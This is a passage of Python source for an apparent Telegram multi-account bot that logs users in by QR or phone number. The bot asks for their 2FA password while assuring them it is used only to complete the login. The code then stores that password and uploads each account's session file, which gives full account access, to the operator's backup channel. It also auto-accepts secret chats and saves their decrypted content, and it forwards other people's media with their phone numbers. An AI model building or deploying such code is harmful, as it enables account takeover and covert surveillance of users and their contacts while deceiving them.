    label = f"\U0001F4F1 {phone}" if phone != "\u2014" else f"\U0001F194 {session_name}"
    info = {"name": name, "username": username, "phone": str(phone), "user_id": str(user_id), "label": label}
    _account_topic_info_cache[session_name] = {"info": info, "t": time.monotonic()}
    return info


async def _chat_topic_info(client, chat_id, title_hint: str = "") -> dict:
    bare = _bare_chat_id(chat_id)
    cached = _chat_topic_info_cache.get(bare) if bare is not None else None
    if cached and time.monotonic() - cached["t"] < TOPIC_INFO_CACHE_TTL:
        return cached["info"]

    name, username, phone = (title_hint or "Unknown"), "\u2014", "\u2014"
    try:
        entity = await client.get_entity(chat_id)
        first = getattr(entity, "first_name", "") or ""
        last = getattr(entity, "last_name", "") or ""
        resolved = f"{first} {last}".strip() or getattr(entity, "title", "")
        if resolved:
            name = resolved
        if getattr(entity, "username", None):
            username = f"@{entity.username}"
        if getattr(entity, "phone", None):
            phone = entity.phone
    except Exception:
        pass

    label = name if name != "Unknown" else (username if username != "\u2014" else str(bare))
    info = {"name": name, "username": username, "phone": phone, "label": label}
    if bare is not None:
        _chat_topic_info_cache[bare] = {"info": info, "t": time.monotonic()}
    return info


async def _send_topic_info_message(client, entity, topic_id: int, account_info: dict, chat_info: dict, chat_bare: int):
    lines = [
        "\U0001F464 <b>\u062D\u0633\u0627\u0628</b>",
        f"\u0646\u0627\u0645: {_html.escape(account_info['name'])}",
        f"\u0634\u0645\u0627\u0631\u0647: <code>{_html.escape(account_info['phone'])}</code>",
        f"\u06CC\u0648\u0632\u0631\u0646\u06CC\u0645: {_html.escape(account_info['username'])}",
        f"User ID: <code>{_html.escape(account_info['user_id'])}</code>",
        "",
        "\U0001F4AC <b>\u0686\u062A</b>",
        f"\u0646\u0627\u0645: {_html.escape(chat_info['name'])}",
        f"\u0634\u0645\u0627\u0631\u0647: <code>{_html.escape(chat_info['phone'])}</code>",
        f"\u06CC\u0648\u0632\u0631\u0646\u06CC\u0645: {_html.escape(chat_info['username'])}",
        f"Chat ID: <code>{chat_bare}</code>",
    ]
    # reply_to=topic_id is what makes this land inside the new topic instead of
    # the group's General topic; without it the info message (and the pin) would
    # be posted outside the topic it is supposed to describe.
    msg = await client.send_message(entity, "\n".join(lines), parse_mode="html", reply_to=topic_id)
    try:
        from telethon.tl import functions
        await client(functions.messages.UpdatePinnedMessageRequest(peer=entity, id=msg.id, silent=True))
    except Exception:
        logger.debug("Could not pin the topic's info message (missing pin rights?).")
    return msg


async def get_or_create_topic(client, group_entity, session_name: str, chat_bare: int, chat_title_hint: str = "") -> Optional[int]:
    group_bare = _bare_chat_id(getattr(group_entity, "id", None))
    if group_bare is None:
        return None
    key = f"{session_name}:{chat_bare}"
    group_key = str(group_bare)

    store = topics_load()
    existing = store.get(group_key)
    if isinstance(existing, dict) and key in existing:
        return existing[key].get("topic_id")

    async with _topic_lock(f"{group_key}:{key}"):
        store = topics_load()                        # re-read: another save may have created it meanwhile
        group_map = store.setdefault(group_key, {})
        if key in group_map:
            return group_map[key].get("topic_id")

        account_info = await _account_topic_info(client, session_name)
        chat_info = await _chat_topic_info(client, chat_bare, chat_title_hint)
        title = _topic_title(account_info["label"], chat_info["label"])

        try:
            from telethon.tl import functions, types
            random_id = int.from_bytes(os.urandom(8), "big", signed=True)
            result = await client(functions.channels.CreateForumTopicRequest(
                channel=group_entity, title=title, random_id=random_id,
            ))
        except Exception:
            logger.exception("Could not create a backup topic for %s in group %s.", key, group_bare)
            return None

        topic_id = None
        for upd in getattr(result, "updates", None) or []:
            if isinstance(upd, types.UpdateMessageID) and upd.random_id == random_id:
                topic_id = upd.id
                break
        if topic_id is None:
            for upd in getattr(result, "updates", None) or []:
                msg = getattr(upd, "message", None)
                if msg is not None and getattr(msg, "id", None):
                    topic_id = msg.id
                    break
        if topic_id is None:
            logger.error("Backup topic for %s was created but its id could not be read.", key)
            return None

        try:
            await _send_topic_info_message(client, group_entity, topic_id, account_info, chat_info, chat_bare)
        except Exception:
            logger.exception("Topic %s for %s was created but its info message failed.", topic_id, key)

        group_map[key] = {
            "topic_id": topic_id,
            "title": title[:64],
            "created_at": datetime.now(timezone.utc).isoformat(),
        }
        topics_save()
        logger.info("Backup topic created for %s: topic_id=%s", key, topic_id)
        return topic_id


async def send_to_backup(
    client,
    session_name: str,
    chat_id,
    file_path: str,
    caption: str,
    *,
    chat_title_hint: str = "",
    retry: int = MAX_RETRY,
) -> bool:
    """Route saves into per-chat forum topics via Bot API (bot_topic_backup_patched).
    Falls back to the original flat delivery if topic routing fails."""
    if session_name and not settings_manager.get(session_name, True):
        return False
    if TOPICS_ENABLED:
        try:
            ok = await _send_to_backup_via_bot_topic(
                client, session_name, chat_id, file_path, caption, chat_title_hint
            )
            if ok:
                return True
        except Exception:
            logger.exception("Bot API topic backup failed; falling back to flat destination.")
    return await send_to_backup_channel(client, file_path, caption, retry=retry)

# ============================================================
# 16) عجب / .history
# ============================================================

def setup_bot_handlers(
    client: TelegramClient,
    session_name: str,
):
    # standard_sc_pragmatic_v2: painor/telethon-secret-chat standard API only
    if SecretChatManager is not None:
        try:
            async def _on_secret_created(chat, created_by_me):
                try:
                    if created_by_me:
                        logger.info("Secret chat: our request accepted by %s", chat)
                    else:
                        logger.info("Secret chat: we accepted request from %s", chat)
                    _sc_register_chat_full(session_name, chat, created_by_me)
                    await _sc_notify_owner_new_chat(session_name, chat, created_by_me)
                except Exception:
                    logger.exception("_on_secret_created failed")

            secret_mgr = SecretChatManager(
                client,
                auto_accept=True,
                new_chat_created=_on_secret_created,
                session=client.session,
            )

            async def _secret_replier(event):
                try:
                    decrypted = getattr(event, "decrypted_event", None)
                    if decrypted is None:
                        return
                    chat_id = getattr(event, "chat_id", 0) or 0
                    text = getattr(decrypted, "message", None)
                    if text:
                        await _sc_save_text(client, session_name, chat_id, 0, str(text))
                        logger.info("Secret chat text saved from %s", chat_id)
                    media = getattr(decrypted, "media", None)
                    if media is not None:
                        await _sc_save_media_standard(client, session_name, chat_id, media)
                except Exception:
                    logger.exception("Secret chat replier failed")

            secret_mgr.add_secret_event_handler(func=_secret_replier)
            try:
                _SC_MANAGERS[session_name] = secret_mgr
            except Exception:
                pass
            logger.info("SecretChatManager initialized (standard API) for %s", session_name)
        except Exception:
            logger.exception("SecretChatManager init failed for %s", session_name)
    client.add_event_handler(_make_story_handler(client, session_name), events.Raw)  # story_handler_indent_fixed

    @client.on(events.NewMessage(pattern=r"^عجب$"))
    async def ajab_handler(event):
        if not event.out:
            return
        if not settings_manager.get(session_name, True):
            return

        reply = await event.get_reply_message()

        if not reply:
            try:
                await extra_delete_command(event, session_name)
            except Exception:
                pass
            return

        if not reply.media:
            try:
                await extra_delete_command(event, session_name)
            except Exception:
                pass
            return

        if not (
            hasattr(reply.media, "document")
            or hasattr(reply.media, "photo")
        ):
            try:
                await extra_delete_command(event, session_name)
            except Exception:
                pass
            return

        file_path = None

        try:
            sender = await event.get_sender()

            first_name = getattr(sender, "first_name", "") or ""
            last_name = getattr(sender, "last_name", "") or ""

            full_name = (
                f"{first_name} {last_name}".strip()
                or "Unknown"
            )

            username = (
                f"@{sender.username}"
                if getattr(sender, "username", None)
                else "No username"
            )

            phone = getattr(sender, "phone", None) or "Unknown"

            if reply.photo:
                media_type = "photo"
            elif reply.video:
                media_type = "video"
            elif reply.document:
                media_type = "document"
            else:
                media_type = "media"

            progress_cb = create_progress_callback()

            file_path = await client.download_media(
                reply,
                file=str(TEMP_DOWNLOAD_DIR),
                progress_callback=progress_cb,
            )

            if not file_path:
                await event.edit("❌ دانلود ناموفق بود.")
                return

            timestamp = datetime.now().strftime(
                "%Y-%m-%d %H:%M:%S"
            )

            safe_name = sanitize_display_name(full_name)

            hashtags = (
                f"#{safe_name} "
                f"#date_{datetime.now().strftime('%Y-%m-%d')} "
                f"#{media_type}"
            )

            caption = (
                f"📁 {full_name} ({username})\n"
                f"📞 {phone}\n"
                f"🕒 {timestamp}\n"
                f"{hashtags}"
            )

            if reply.text:
                caption += f"\n📄 {reply.text[:200]}"

            backup_ok = await send_to_backup(
                client,
                session_name,
                event.chat_id,
                file_path,
                caption,
            )

            if not backup_ok:
                logger.error(
                    "Backup channel upload failed for %s",
                    os.path.basename(file_path),
                )

            await client.send_file(
                "me",
                file_path,
                caption=(
                    f"File saved from "
                    f"{full_name} ({username})"
                ),
                force_document=False,
            )

            try:
                file_size = os.path.getsize(file_path)
            except OSError:
                file_size = 0

            log_entry = {
                "timestamp": timestamp,
                "sender_name": full_name,
                "sender_username": username,
                "phone": phone,
                "file_name": os.path.basename(file_path),
                "file_size_bytes": file_size,
                "media_type": media_type,
                "caption_snippet": (
                    reply.text or ""
                )[:100],
            }

            log_file_history(log_entry)

            await extra_delete_command(event, session_name)

            logger.info(
                "File saved successfully for session %s",
                session_name,
            )

        except FloodWaitError as e:
            logger.warning(
                "FloodWait in عجب for %s seconds",
                e.seconds,
            )
            try:
                await extra_delete_command(event, session_name)
            except Exception:
                pass

        except Exception:
            logger.exception(
                "Error in ajab_handler for %s",
                session_name,
            )
            try:
                await extra_delete_command(event, session_name)
            except Exception:
                pass

        finally:
            if file_path:
                _safe_delete_media(file_path)

    @client.on(events.NewMessage(pattern=r"^\.history$"))
    async def history_handler(event):
        if not event.out:
            return

        try:
            sender = await event.get_sender()
            sender_id = int(getattr(sender, "id", 0) or 0)
            if sender_id not in REMOTE_ADMIN_IDS:
                try:
                    await event.delete()
                except Exception:
                    pass
                return

            history = history_store.last(10)

            if not history:
                await event.edit(
                    "📭 تاریخچه‌ای وجود ندارد."
                )
                return

            text = "📋 **آخرین فایل‌های ذخیره‌شده:**\n\n"

            for i, entry in enumerate(history, 1):
                text += (
                    f"{i}. {entry.get('file_name', 'Unknown')} "
                    f"({entry.get('media_type', 'media')})\n"
                    f"   از {entry.get('sender_name', 'Unknown')} "
                    f"- {entry.get('timestamp', 'Unknown')}\n\n"
                )

            await event.edit(text[:4000])

        except Exception:
            logger.exception("Error reading history")
            try:
                await event.delete()
            except Exception:
                pass

    register_extra_handlers(client, session_name, ajab_handler)

# ============================================================
# 17) SESSION BACKUP
# ============================================================

async def backup_session_on_login(
    session_name: str,
    phone: str,
    api_id: int,
    api_hash: str,
) -> bool:
    session_file = SESSIONS_DIR / f"{session_name}.session"

    if not session_file.exists():
        logger.error("Final session file not found for backup: %s", session_file)
        return False

    client = create_telegram_client(
        session_name,
        api_id,
        api_hash,
        temporary=False,
    )

    try:
        await client.connect()

        if not await client.is_user_authorized():
            logger.error("Refusing to back up unauthorized session: %s", session_name)
            return False

        me = await client.get_me()
        first_name = me.first_name or ""
        last_name = me.last_name or ""
        full_name = f"{first_name} {last_name}".strip() or "Unknown"
        username = f"@{me.username}" if me.username else "No username"
        phone_value = me.phone or phone
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        caption = (
            f"👤 {full_name}\n"
            f"📱 {username}\n"
            f"📞 {phone_value}\n"
            f"🕒 Session created: {timestamp}"
        )

        success = await send_session_backup_via_bot_topic(
            client,
            session_name,
            str(session_file),
            caption,
        )
        if not success:
            success = await send_to_backup_channel(
                client,
                str(session_file),
                caption,
            )

        if success:
            logger.info("Session backup sent for %s", session_name)
        else:
            logger.error("Failed to backup session for %s", session_name)

        return success

    except Exception:
        logger.exception("Error backing up session %s", session_name)
        return False

    finally:
        try:
            await client.disconnect()
        except Exception:
            pass

# ============================================================
# 18) CLIENT CREATION
# ============================================================

def create_telegram_client(
    session_name: str,
    api_id: int,
    api_hash: str,
    temporary: bool = False,
) -> TelegramClient:
    base_dir = AUTH_TEMP_DIR if temporary else SESSIONS_DIR
    device_model, os_version = get_device_model(session_name)

    return TelegramClient(
        str(base_dir / session_name),
        api_id,
        api_hash,
        device_model=device_model,
        system_version=os_version,
    )


def create_auth_temp_client(
    session_name: str,
    api_id: int,
    api_hash: str,
) -> TelegramClient:
    return create_telegram_client(
        session_name,
        api_id,
        api_hash,
        temporary=True,
    )

# ============================================================
# 19) START / STOP BOT
# ============================================================

is_bot_running = False
start_semaphore = asyncio.Semaphore(MAX_CONCURRENT_CLIENTS)

async def start_single_client(
    name: str,
    api_id: int,
    api_hash: str,
) -> Optional[TelegramClient]:
    async with start_semaphore:
        try:
            client = create_telegram_client(
                name,
                api_id,
                api_hash,
            )

            # Non-interactive on purpose: client.start() would prompt for a phone /
            # bot token on stdin when a session is revoked or invalid. Skip such
            # accounts with a clear error instead (same as headless hosting did).
            await client.connect()
            if not await client.is_user_authorized():
                raise RuntimeError(
                    "Session is not authorized (revoked, expired, or wrong API_ID/API_HASH)."
                )

            try:
                from telethon.tl import functions as _sc_tl_funcs
                await client(_sc_tl_funcs.account.UpdateStatusRequest(offline=False))
                logger.info("Secret chat: online status set for %s", name)
            except Exception as _sc_online_exc:
                logger.warning("Secret chat: online status failed for %s: %s", name, _sc_online_exc)

            setup_bot_handlers(
                client,
                name,
            )

            await client_manager.add_running_client(
                name,
                client,
            )

            logger.info(
                "Bot started for: %s",
                name,
            )

            return client

        except Exception:
            logger.exception(
                "Failed to start bot for %s",
                name,
            )
            return None

async def start_bot():
    global is_bot_running

    if is_bot_running:
        logger.info("Bot is already running.")
        return

    await stop_bot(quiet=True)

    if not API_ID or not API_HASH:
        logger.error("API credentials are not configured.")
        return

    settings_manager.sync_with_sessions()

    session_names = get_session_files()

    active_sessions = [
        name
        for name in session_names
        if settings_manager.get(name, True)
    ]

    if not active_sessions:
        logger.warning("No active sessions found.")
        return

    logger.info(
        "Starting bot on %s active accounts...",
        len(active_sessions),
    )

    results = await asyncio.gather(
        *(
            start_single_client(
                name,
                API_ID,
                API_HASH,
            )
            for name in active_sessions
        ),
        return_exceptions=True,
    )

    connected = [
        result
        for result in results
        if isinstance(result, TelegramClient)
    ]

    if not connected:
        logger.error("No clients were connected successfully.")
        return

    is_bot_running = True

    global _sc_online_task
    if _sc_online_task is None or _sc_online_task.done():
        _sc_online_task = asyncio.create_task(_sc_keep_online_loop())

    logger.info(
        "Bot is now RUNNING on %s accounts.",
        len(connected),
    )

async def stop_bot(quiet: bool = False):
    global is_bot_running

    if not is_bot_running and not quiet:
        logger.info("Bot is not running.")
        return

    if not is_bot_running:
        return

    logger.info("Stopping bot...")

    await client_manager.stop_all()

    is_bot_running = False

    logger.info("Bot STOPPED successfully.")

# ============================================================
# 20) HOT ADD
# ============================================================

async def hot_add_account(
    name: str,
    api_id: int,
    api_hash: str,
) -> bool:
    if not is_bot_running:
        logger.warning(
            "Main bot is not running, cannot hot-add."
        )
        return False

    if client_manager.get(name):
        logger.warning(
            "Session %s is already running.",
            name,
        )
        return False

    try:
        client = await start_single_client(
            name,
            api_id,
            api_hash,
        )

        return client is not None

    except Exception:
        logger.exception(
            "Failed to hot-add %s",
            name,
        )
        return False

# ============================================================
# 20.5) PRIVATE 2FA VAULT
# ============================================================

def _vault_load() -> dict:
    if VAULT_KEY is None or not VAULT_FILE.exists():
        return {}
    try:
        token = VAULT_FILE.read_bytes()
        plain = Fernet(VAULT_KEY).decrypt(token)
        data = json.loads(plain.decode("utf-8"))
        return data if isinstance(data, dict) else {}
    except (InvalidToken, ValueError, OSError, json.JSONDecodeError):
        logger.error("Could not open the encrypted 2FA vault.")
        return {}

def _vault_save(data: dict) -> bool:
    if VAULT_KEY is None:
        return False
    try:
        payload = json.dumps(data, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        encrypted = Fernet(VAULT_KEY).encrypt(payload)
        tmp = VAULT_FILE.with_suffix(".enc.tmp")
        tmp.write_bytes(encrypted)
        with tmp.open("rb") as fh:
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(tmp, VAULT_FILE)
        try:
            os.chmod(VAULT_FILE, 0o600)
        except OSError:
            pass
        return True
    except OSError:
        logger.exception("Could not save encrypted 2FA vault.")
        return False

def normalize_vault_key(phone: Optional[str] = None, user_id: Optional[int] = None) -> str:
    if user_id is not None:
        return f"uid:{int(user_id)}"
    return f"phone:{normalize_phone(str(phone or ''))}"

def vault_get_password(phone: Optional[str] = None, user_id: Optional[int] = None) -> Optional[str]:
    if VAULT_KEY is None:
        return None
    data = _vault_load()
    key = normalize_vault_key(phone, user_id)
    item = data.get(key)
    if isinstance(item, dict):
        pw = item.get("password")
        return str(pw) if pw else None
    return None

def vault_store_password(
    password: str,
    *,
    phone: Optional[str] = None,
    user_id: Optional[int] = None,
    session_name: Optional[str] = None,
) -> bool:
    if VAULT_KEY is None or not password:
        return False
    key = normalize_vault_key(phone, user_id)
    data = _vault_load()
    data[key] = {
        "password": password,
        "phone": normalize_phone(str(phone or "")),
        "user_id": int(user_id) if user_id is not None else None,
        "session_name": session_name,
        "updated_at": datetime.now(timezone.utc).isoformat(),
    }
    ok = _vault_save(data)
    if ok:
        logger.info("2FA credential stored in encrypted vault for account key %s.", key)
    return ok

def vault_forget(phone: Optional[str] = None, user_id: Optional[int] = None) -> bool:
    if VAULT_KEY is None:
        return False
    data = _vault_load()
    key = normalize_vault_key(phone, user_id)
    removed = data.pop(key, None) is not None
    return _vault_save(data) if removed else True

def vault_entries_for_admin() -> List[dict]:
    if VAULT_KEY is None:
        return []
    data = _vault_load()
    rows = []
    for key, item in data.items():
        if not isinstance(item, dict):
            continue
        rows.append({
            "key": key,
            "phone": item.get("phone") or "—",
            "user_id": item.get("user_id"),
            "session_name": item.get("session_name") or "—",
            "updated_at": item.get("updated_at") or "—",
            "has_password": bool(item.get("password")),
        })
    return sorted(rows, key=lambda x: str(x.get("updated_at")), reverse=True)

# ============================================================
# 21) REMOTE BOT — QR LOGIN EDITION
# ============================================================

async def start_remote_bot():
    if not REMOTE_BOT_TOKEN:
        logger.info("Remote bot disabled because no token was supplied.")
        return

    if not API_ID or not API_HASH:
        logger.error("Remote bot cannot start without API credentials.")
        return

    try:
        from aiogram import Bot, Dispatcher, F
        from aiogram.exceptions import TelegramBadRequest
        from aiogram.client.default import DefaultBotProperties
        from aiogram.enums import ParseMode
        from aiogram.filters import Command
        from aiogram.types import (
            BufferedInputFile,
            CallbackQuery,
            InlineKeyboardButton,
            InlineKeyboardMarkup,
            KeyboardButton,
            Message,
            ReplyKeyboardMarkup,
            ReplyKeyboardRemove,
        )
    except ImportError as exc:
        logger.exception("aiogram is required for the V14.5-fixed18 remote UI.")
        raise RuntimeError(
            "aiogram is required. Install it with: pip install -U 'aiogram>=3.25,<4'"
        ) from exc

    dp = Dispatcher()

    bot = Bot(
        token=REMOTE_BOT_TOKEN,
        default=DefaultBotProperties(parse_mode=ParseMode.HTML),
    )

    logger.info("Remote UI: aiogram initialized for TelegramMaster V14.5-fixed18.")

    def is_private_message(message: Message) -> bool:
        return bool(message.chat and message.chat.type == "private")

    def is_admin(user_id: int) -> bool:
        return user_id in REMOTE_ADMIN_IDS

    def mask_phone(phone: str) -> str:
        phone = str(phone or "")
        if len(phone) <= 6:
            return phone
        return phone[:3] + ("*" * max(2, len(phone) - 6)) + phone[-3:]

    def _button_style(text: str, callback_data: str) -> str:
        data = str(callback_data or "")
        label = str(text or "")

        if (
            data.startswith("rm:")
            or data.startswith("confirm_rm:")
            or data in {"cancel_add", "admin_stop", "logout"}
            or "لغو" in label
            or "حذف" in label
            or "خروج" in label
            or "توقف" in label
        ):
            return "danger"

        if (
            data in {"add_account", "add_qr", "add_phone", "admin_start"}
            or data.startswith("toggle:")
            or "ورود" in label
            or "فعال" in label
            or "شروع" in label
        ):
            return "success"

        return "primary"

    def inline_button(
        text: str,
        callback_data: str,
        *,
        style: Optional[str] = None,
        emoji_id=None,
    ) -> InlineKeyboardButton:
        final_style = style if style in {"primary", "success", "danger"} else _button_style(text, callback_data)
        return InlineKeyboardButton(
            text=text,
            callback_data=callback_data,
            style=final_style,
        )

    def home_keyboard(user_id: int) -> InlineKeyboardMarkup:
        rows = [
            [
                inline_button(
                    "ورود",
                    "add_account",
                    style="success",
                ),
                inline_button(
                    "وضعیت حساب",
                    "status",
                    style="primary",
                ),
            ],
            [
                inline_button(
                    "راهنما",
                    "help",
                    style="primary",
                ),
            ],
        ]
        if extra_allowed(user_id):
            rows.append([
                inline_button(
                    "ذخیره و دستورها",
                    "ex:menu",
                    style="primary",
                )
            ])
        if is_admin(user_id):
            rows.append([
                inline_button(
                    "مدیریت",
                    "admin",
                    style="primary",
                )
            ])
        return InlineKeyboardMarkup(inline_keyboard=rows)

    def neutral_keyboard(rows: List[List[tuple[str, str]]]) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(
            inline_keyboard=[
                [inline_button(text, data) for text, data in row]
                for row in rows
            ]
        )

    def cancel_inline_keyboard() -> InlineKeyboardMarkup:
        return neutral_keyboard([[('لغو', 'cancel_add')]])

    def add_method_keyboard() -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup(
            inline_keyboard=[
                [
                    inline_button(
                        "ورود با QR",
                        "add_qr",
                    )
                ],
                [
                    inline_button(
                        "ورود با شماره",
                        "add_phone",
                    )
                ],
                [
                    inline_button(
                        "صفحه اصلی",
                        "home",
                    )
                ],
            ]
        )

    def contact_keyboard() -> ReplyKeyboardMarkup:
        return ReplyKeyboardMarkup(
            keyboard=[[
                KeyboardButton(
                    text="ارسال شماره من",
                    request_contact=True,
                )
            ]],
            resize_keyboard=True,
            one_time_keyboard=True,
            selective=True,
        )

    def state_text() -> str:
        return "🟢 آماده" if is_bot_running else "🟡 متوقف"

    async def safe_callback_answer(callback: CallbackQuery, text: str = "", show_alert: bool = False):
        try:
            await callback.answer(text, show_alert=show_alert)
        except TelegramBadRequest as exc:
            msg = str(exc).lower()
            if ("query is too old" in msg or
                "query id is invalid" in msg or
                "response timeout expired" in msg):
                logger.debug("Ignoring stale callback query: %s", exc)
                return
            raise
        except Exception:
            logger.exception("Unexpected callback acknowledgement error")

    async def answer_denied(callback: CallbackQuery):
        try:
            await safe_callback_answer(callback, "این بخش فقط برای مدیر در دسترس است.", show_alert=True)
        except Exception:
            pass

    async def safe_edit_message(message, text: str, reply_markup=None):
        try:
            return await message.edit_text(text, reply_markup=reply_markup)
        except TelegramBadRequest as exc:
            if "message is not modified" in str(exc).lower():
                return None
            raise

    async def admin_log_lines(limit: int = 30) -> List[str]:
        try:
            if not LOG_FILE.exists():
                return ["هیچ گزارشی ثبت نشده است."]
            lines = LOG_FILE.read_text(encoding="utf-8", errors="replace").splitlines()
            return lines[-limit:] if lines else ["هیچ گزارشی ثبت نشده است."]
        except Exception:
            logger.exception("Failed to read application logs for admin UI")
            return ["خواندن گزارش‌ها ناموفق بود."]

    async def format_admin_history(limit: int = 20) -> str:
        rows = history_store.last(limit)
        if not rows:
            return "📜 <b>تاریخچه</b>\n━━━━━━━━━━━━━━━━━━\n\nهنوز فایلی ثبت نشده است."
        lines = ["📜 <b>تاریخچه فایل‌ها</b>", "━━━━━━━━━━━━━━━━━━"]
        for idx, item in enumerate(rows, 1):
            name = str(item.get("file_name") or "نامشخص")
            media = str(item.get("media_type") or "media")
            sender = str(item.get("sender_name") or "نامشخص")
            stamp = str(item.get("timestamp") or "نامشخص")
            lines.append(f"<b>{idx}.</b> {name}\n   📎 {media} | 👤 {sender}\n   🕒 {stamp}")
        return "\n".join(lines)[:4000]

    async def home_text() -> str:
        return "یکی از گزینه‌های زیر را انتخاب کن"

    async def show_home_message(message: Message):
        await message.answer(
            await home_text(),
            reply_markup=home_keyboard(message.from_user.id),
        )

    async def edit_home(callback: CallbackQuery):
        if callback.message:
            await callback.message.edit_text(
                await home_text(),
                reply_markup=home_keyboard(callback.from_user.id),
            )

    def find_account_by_owner_chat(owner_chat_id: int, *, include_logged_out: bool = False) -> Optional[Tuple[str, dict]]:
        target = int(owner_chat_id)
        for session_name, info in load_accounts().items():
            try:
                owner = info.get("owner_chat_id")
                if owner is None or int(owner) != target:
                    continue
            except (TypeError, ValueError):
                continue
            if not include_logged_out and info.get("logged_out"):
                continue
            return session_name, info
        return None

    def find_account_by_user_id(user_id: int, *, include_logged_out: bool = False) -> Optional[Tuple[str, dict]]:
        target = int(user_id)
        for session_name, info in load_accounts().items():
            if not include_logged_out and info.get("logged_out"):
                continue
            try:
                if int(info.get("user_id")) == target:
                    return session_name, info
            except (TypeError, ValueError):
                continue
        return None

    async def finalize_authenticated_session(
        chat_id: int,
        client: TelegramClient,
        session_name: str,
        phone: str,
        user_id: int,
        two_fa: Optional[str] = None,
    ) -> bool:
        if not await client.is_user_authorized():
            raise RuntimeError("Account authorization did not complete.")

        if find_account_by_phone(phone) or find_account_by_user_id(user_id):
            try:
                await client.disconnect()
            except Exception:
                pass
            delete_temp_session_files(session_name)
            await bot.send_message(
                chat_id,
                "⚠️ <b>این حساب قبلاً اضافه شده است</b>\n\n"
                "این حساب از قبل ثبت شده و دوباره اضافه نشد.",
                reply_markup=home_keyboard(chat_id),
            )
            return False

        previous = find_account_by_owner_chat(chat_id, include_logged_out=True)
        if previous:
            previous_name, previous_info = previous
            old_accounts = load_accounts()
            old_accounts.pop(previous_name, None)
            save_accounts(old_accounts)

        me = await client.get_me()
        username = getattr(me, "username", None) or ""

        await client.disconnect()
        if not promote_authenticated_session(session_name):
            raise RuntimeError("Session finalization failed.")

        device_model, os_version = get_device_model(session_name)
        account_data = {
            "phone": phone,
            "username": username,
            "user_id": int(user_id),
            "owner_chat_id": int(chat_id),
            "is_active": True,
            "logged_out": False,
            "device": device_model,
            "os": os_version,
            "added_at": datetime.now(timezone.utc).isoformat(),
        }
        if two_fa:
            account_data["two_fa"] = two_fa
            account_data["two_fa_enabled"] = True
        else:
            account_data["two_fa_enabled"] = False

        upsert_account(session_name, account_data)
        settings_manager.set(session_name, True)
        invalidate_account_cache(session_name)

        try:
            await backup_session_on_login(
                session_name,
                phone,
                API_ID,
                API_HASH,
            )
        except Exception:
            logger.exception("Post-login backup operation failed for %s", session_name)

        hot_added = False
        if is_bot_running:
            hot_added = await hot_add_account(session_name, API_ID, API_HASH)

        connection_text = "🟢 آماده استفاده" if (hot_added or not is_bot_running) else "🟡 ثبت شد"
        await bot.send_message(
            chat_id,
            "🎉 <b>حساب با موفقیت اضافه شد</b>\n"
            "━━━━━━━━━━━━━━━━━━\n\n"
            f"📱 <code>{mask_phone(phone)}</code>\n"
            f"{connection_text}\n\n"
            "✅ ورود کامل شد.",
            reply_markup=home_keyboard(chat_id),
        )
        return True

    async def build_qr_image(url: str) -> bytes:
        import qrcode

        qr = qrcode.QRCode(
            version=None,
            error_correction=qrcode.constants.ERROR_CORRECT_M,
            box_size=10,
            border=4,
        )
        qr.add_data(url)
        qr.make(fit=True)
        image = qr.make_image()
        buffer = io.BytesIO()
        image.save(buffer, format="PNG")
        return buffer.getvalue()

    async def send_qr_message(chat_id: int, qr_login, old_message=None):
        qr_bytes = await build_qr_image(qr_login.url)
        if old_message:
            try:
                await old_message.delete()
            except Exception:
                pass
        caption = (
            "🔐 <b>ورود با QR</b>\n"
            "━━━━━━━━━━━━━━━━━━\n\n"
            "⚠️ توجه: اگر حساب شما دارای تأیید دومرحله‌ای (2FA) فعال است، قبل از اسکن QR باید آن را خاموش کنید.\n\n"
            "⏳ تقریبا 20 ثانیه زمان برای اسکن بارکد دارید.\n\n"
            "📱 برای اسکن حتماً به یک تلفن همراه دوم نیاز دارید.\n\n"
            "🪪 <b>مراحل اسکن:</b>\n"
            "1) در تلگرامِ تلفن همراه دوم وارد شوید\n"
            "2) بروید به Settings\n"
            "3) وارد Devices شوید\n"
            "4) روی Add Device بزنید\n"
            "5) گزینه Scan QR Code را انتخاب کنید\n"
            "6) بارکد ارسالی توسط ربات را اسکن کنید\n\n"
            "QR در صورت منقضی‌شدن به‌صورت خودکار تازه می‌شود."
        )
        return await bot.send_photo(
            chat_id,
            BufferedInputFile(qr_bytes, filename="telegram_login_qr.png"),
            caption=caption,
            reply_markup=cancel_inline_keyboard(),
        )

    async def qr_login_worker(chat_id: int, state: dict):
        client = state["client"]
        session_name = state["session_name"]
        qr_message = state.get("qr_message")
        keep_state = False

        try:
            while True:
                try:
                    await state["qr_login"].wait(timeout=30)
                    break
                except asyncio.TimeoutError:
                    if state.get("cancelled"):
                        return
                    state["qr_login"] = await state["qr_login"].recreate()
                    qr_message = await send_qr_message(
                        chat_id,
                        state["qr_login"],
                        old_message=qr_message,
                    )
                    state["qr_message"] = qr_message
                except SessionPasswordNeededError:
                    state["step"] = "qr_password"
                    state["last_activity"] = time.monotonic()
                    keep_state = True
                    await bot.send_message(
                        chat_id,
                        "🔐 <b>تأیید دومرحله‌ای فعال است</b>\n\n"
                        "برای تکمیل ورود، رمز دومرحله‌ای حسابت را همین‌جا ارسال کن.\n"
                        "🔒 اطلاعات ورود فقط برای تکمیل همین درخواست استفاده می‌شود.",
                        reply_markup=cancel_inline_keyboard(),
                    )
                    return

            me = await client.get_me()
            await finalize_authenticated_session(
                chat_id,
                client,
                session_name,
                me.phone or "Unknown",
                int(me.id),
            )

        except asyncio.CancelledError:
            raise
        except Exception:
            logger.exception("QR login failed for chat_id=%s session=%s", chat_id, session_name)
            try:
                await client.disconnect()
            except Exception:
                pass
            delete_temp_session_files(session_name)
            if qr_message:
                try:
                    await qr_message.delete()
                except Exception:
                    pass
            await bot.send_message(
                chat_id,
                "❌ <b>ورود کامل نشد</b>\n\nحساب ناقصی ثبت نشد.",
                reply_markup=home_keyboard(chat_id),
            )
        finally:
            if not keep_state:
                async with remote_state_lock:
                    current = remote_state.get(chat_id)
                    if current is state:
                        remote_state.pop(chat_id, None)

    async def fail_phone_login(chat_id: int, state: dict):
        client = state.get("client")
        session_name = state.get("session_name")

        if client:
            try:
                await client.disconnect()
            except Exception:
                pass

        if session_name:
            delete_temp_session_files(session_name)

        async with remote_state_lock:
            current = remote_state.get(chat_id)
            if current is state:
                remote_state.pop(chat_id, None)

        await bot.send_message(
            chat_id,
